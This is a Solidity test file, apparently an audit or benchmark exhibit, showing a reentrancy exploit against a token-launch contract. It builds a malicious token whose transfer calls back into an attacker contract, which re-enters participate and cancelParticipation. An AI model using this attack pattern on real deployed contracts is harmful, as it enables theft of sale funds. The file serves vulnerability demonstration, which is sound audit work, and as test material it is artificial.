// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

interface ITransferCallback_441_L00_r5 {
    function onTokenTransfer() external;
}

contract MaliciousToken_441_L00_r5 {
    string public name = "Malicious";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    uint256 public totalSupply;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public callback;
    bool public armed;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function setCallback(address c) external {
        callback = c;
    }

    function setArmed(bool a) external {
        armed = a;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amount, "allowance");
        allowance[from][msg.sender] = a - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        if (armed && callback != address(0)) {
            armed = false;
            ITransferCallback_441_L00_r5(callback).onTokenTransfer();
        }
    }
}

contract Attacker_441_L00_r5 {
    Launch public launch;
    MaliciousToken_441_L00_r5 public token;

    ParticipationRequest public reenterReq;
    bytes public reenterSig;
    CancelParticipationRequest public cancelReq;
    bytes public cancelSig;

    bool public reenterParticipateOk;
    bool public reenterCancelOk;
    uint256 public staleTokenAmount;
    uint256 public staleCurrencyAmount;
    uint256 public staleUserTokens;

    constructor(Launch _launch, MaliciousToken_441_L00_r5 _token) {
        launch = _launch;
        token = _token;
    }

    function approveToken(uint256 amount) external {
        token.approve(address(launch), amount);
    }

    function participate(ParticipationRequest calldata req, bytes calldata sig) external {
        launch.participate(req, sig);
    }

    function setReentryData(
        ParticipationRequest calldata _req,
        bytes calldata _sig,
        CancelParticipationRequest calldata _cancelReq,
        bytes calldata _cancelSig
    ) external {
        reenterReq = _req;
        reenterSig = _sig;
        cancelReq = _cancelReq;
        cancelSig = _cancelSig;
    }

    function cancel(CancelParticipationRequest calldata req, bytes calldata sig) external {
        launch.cancelParticipation(req, sig);
    }

    function onTokenTransfer() external {
        ParticipationInfo memory info = launch.getParticipationInfo(cancelReq.launchParticipationId);
        staleTokenAmount = info.tokenAmount;
        staleCurrencyAmount = info.currencyAmount;
        staleUserTokens = launch.getUserTokensByLaunchGroup(cancelReq.launchGroupId, cancelReq.userId);

        ParticipationRequest memory req = reenterReq;
        bytes memory sig = reenterSig;
        try launch.participate(req, sig) {
            reenterParticipateOk = true;
        } catch {}

        CancelParticipationRequest memory cReq = cancelReq;
        bytes memory cSig = cancelSig;
        try launch.cancelParticipation(cReq, cSig) {
            reenterCancelOk = true;
        } catch {}
    }
}

contract Exploit_441_L00_r5 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MaliciousToken_441_L00_r5 token = new MaliciousToken_441_L00_r5();
        Attacker_441_L00_r5 attacker = new Attacker_441_L00_r5(launch, token);

        _attacker(address(attacker));
        _protocol(address(launch));
        _measureToken(address(token));

        bytes32 groupId = bytes32("maliciousGroup");
        _setupGroup(groupId, token);

        token.mint(address(attacker), 2000e18);
        attacker.approveToken(2000e18);

        ParticipationRequest memory req1 = _makeParticipationRequest(
            groupId, bytes32("pid1"), bytes32("uid1"), address(attacker), 1000e18, address(token)
        );
        bytes memory sig1 = _signRequest(abi.encode(req1));
        attacker.participate(req1, sig1);

        ParticipationRequest memory req2 = _makeParticipationRequest(
            groupId, bytes32("pid2"), bytes32("uid2"), address(attacker), 1000e18, address(token)
        );
        bytes memory sig2 = _signRequest(abi.encode(req2));

        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: bytes32("pid1"),
            userId: bytes32("uid1"),
            userAddress: address(attacker),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        attacker.setReentryData(req2, sig2, cancelReq, cancelSig);
        token.setCallback(address(attacker));
        token.setArmed(true);

        attacker.cancel(cancelReq, cancelSig);

        assertTrue(attacker.reenterParticipateOk(), "reentrancy blocked");
    }

    function _setupGroup(bytes32 groupId, MaliciousToken_441_L00_r5 token) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(token), cfg, settings);
        vm.stopPrank();
    }

    function _makeParticipationRequest(
        bytes32 groupId,
        bytes32 pid,
        bytes32 uid,
        address user,
        uint256 amount,
        address curr
    ) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            tokenAmount: amount,
            currency: curr,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
